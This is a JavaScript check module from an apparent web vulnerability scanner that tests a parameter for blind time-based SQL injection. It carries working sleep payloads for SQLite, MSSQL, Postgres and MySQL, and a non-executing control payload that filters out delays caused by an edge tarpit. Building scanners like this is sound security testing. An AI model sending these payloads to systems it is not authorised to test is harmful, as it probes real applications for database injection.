'use strict';

module.exports = {
  id: 'sqli-time',
  name: 'SQL injection (time-based)',
  category: 'Injection',
  severity: 'High',
  description: 'Sends database-specific sleep payloads and compares the response time to a baseline. Time-based injection is slower and noisier, but it still proves the parameter reaches the query when the response is blind.',
  tags: ['sqli', 'blind', 'time'],
  intrusive: true,
  params: [
    { name: 'path', label: 'Endpoint path', default: '/sqli', placeholder: '/product' },
    { name: 'param', label: 'Parameter', default: 'id' },
    { name: 'value', label: 'Base value', default: '1' },
    { name: 'delayMs', label: 'Sleep (ms)', type: 'number', default: 2500 },
  ],
  async run(ctx) {
    const path = String(ctx.params.path || '/sqli');
    const param = String(ctx.params.param || 'id');
    const value = String(ctx.params.value || '1');
    const delay = Math.max(1000, Math.min(6000, Number(ctx.params.delayMs) || 2500));
    const get = async (suffix) => {
      const url = `${path}${path.includes('?') ? '&' : '?'}${encodeURIComponent(param)}=${encodeURIComponent(value + suffix)}`;
      return ctx.http(url, { timeoutMs: delay + 6000 });
    };
    const baseline = await get('');
    if (!baseline.ok) { ctx.log(`baseline failed: ${baseline.error}`); return; }
    const payloads = [
      { db: 'sqlite', suffix: ` AND sleep(${delay})` },
      { db: 'mssql', suffix: `'; WAITFOR DELAY '0:0:${Math.ceil(delay / 1000)}'--` },
      { db: 'postgres', suffix: `' AND pg_sleep(${(delay / 1000).toFixed(1)})--` },
      { db: 'mysql', suffix: `' AND SLEEP(${(delay / 1000).toFixed(1)})--` },
    ];
    for (const payload of payloads) {
      const res = await get(payload.suffix);
      if (!res.ok && res.error === 'timeout') {
        ctx.log(`${payload.db}: request hit the client timeout (possible, not proven)`);
        continue;
      }
      if (!res.ok) { ctx.log(`${payload.db}: ${res.error}`); continue; }
      const delta = res.timeMs - baseline.timeMs;
      ctx.log(`${payload.db} → ${res.timeMs}ms (baseline ${baseline.timeMs}ms, delta ${delta}ms)`);
      if (delta < delay * 0.7) continue;

      /* A delay is only evidence if the same delay does NOT happen for a
       * syntactically broken payload. On a real scan this check reported
       * "mysql SLEEP" at High with delta 2225ms, and the truth was a Cloudflare
       * tarpit: the baseline answered in 404ms because it was a 404 page, and
       * the SQL payload was held by the edge. The control below sends a payload
       * that cannot execute (an unbalanced quote and a comment) and must come
       * back FAST. If it is also slow, the delay belongs to the edge, not the
       * database, and there is no finding. */
      const control = await get(`'${'--'} ${ctx.marker('nc')}`);
      const controlDelta = control.ok ? control.timeMs - baseline.timeMs : null;
      if (!control.ok || (controlDelta !== null && controlDelta >= delay * 0.7)) {
        ctx.log(`${payload.db}: control payload was also slow (${control.ok ? `${control.timeMs}ms` : control.error}) — the delay is not from the database`);
        continue;
      }
      const reach = require('../../waf-detect').classify(res);
      if (!reach.reached) {
        ctx.log(`${payload.db}: ${reach.detail}`);
        continue;
      }

      ctx.finding({
        severity: 'High',
        title: `Time-based SQL injection in "${param}" (${payload.db})`,
        endpoint: res.url,
        param,
        payload: value + payload.suffix,
        confidence: 'confirmed',
        evidence: {
          db: payload.db,
          baselineMs: baseline.timeMs,
          payloadMs: res.timeMs,
          deltaMs: delta,
          controlMs: control.timeMs,
          controlDeltaMs: controlDelta,
          note: 'a non-executing control payload stayed fast, so the delay is the database sleeping',
        },
      });
      return;
    }
  },
};
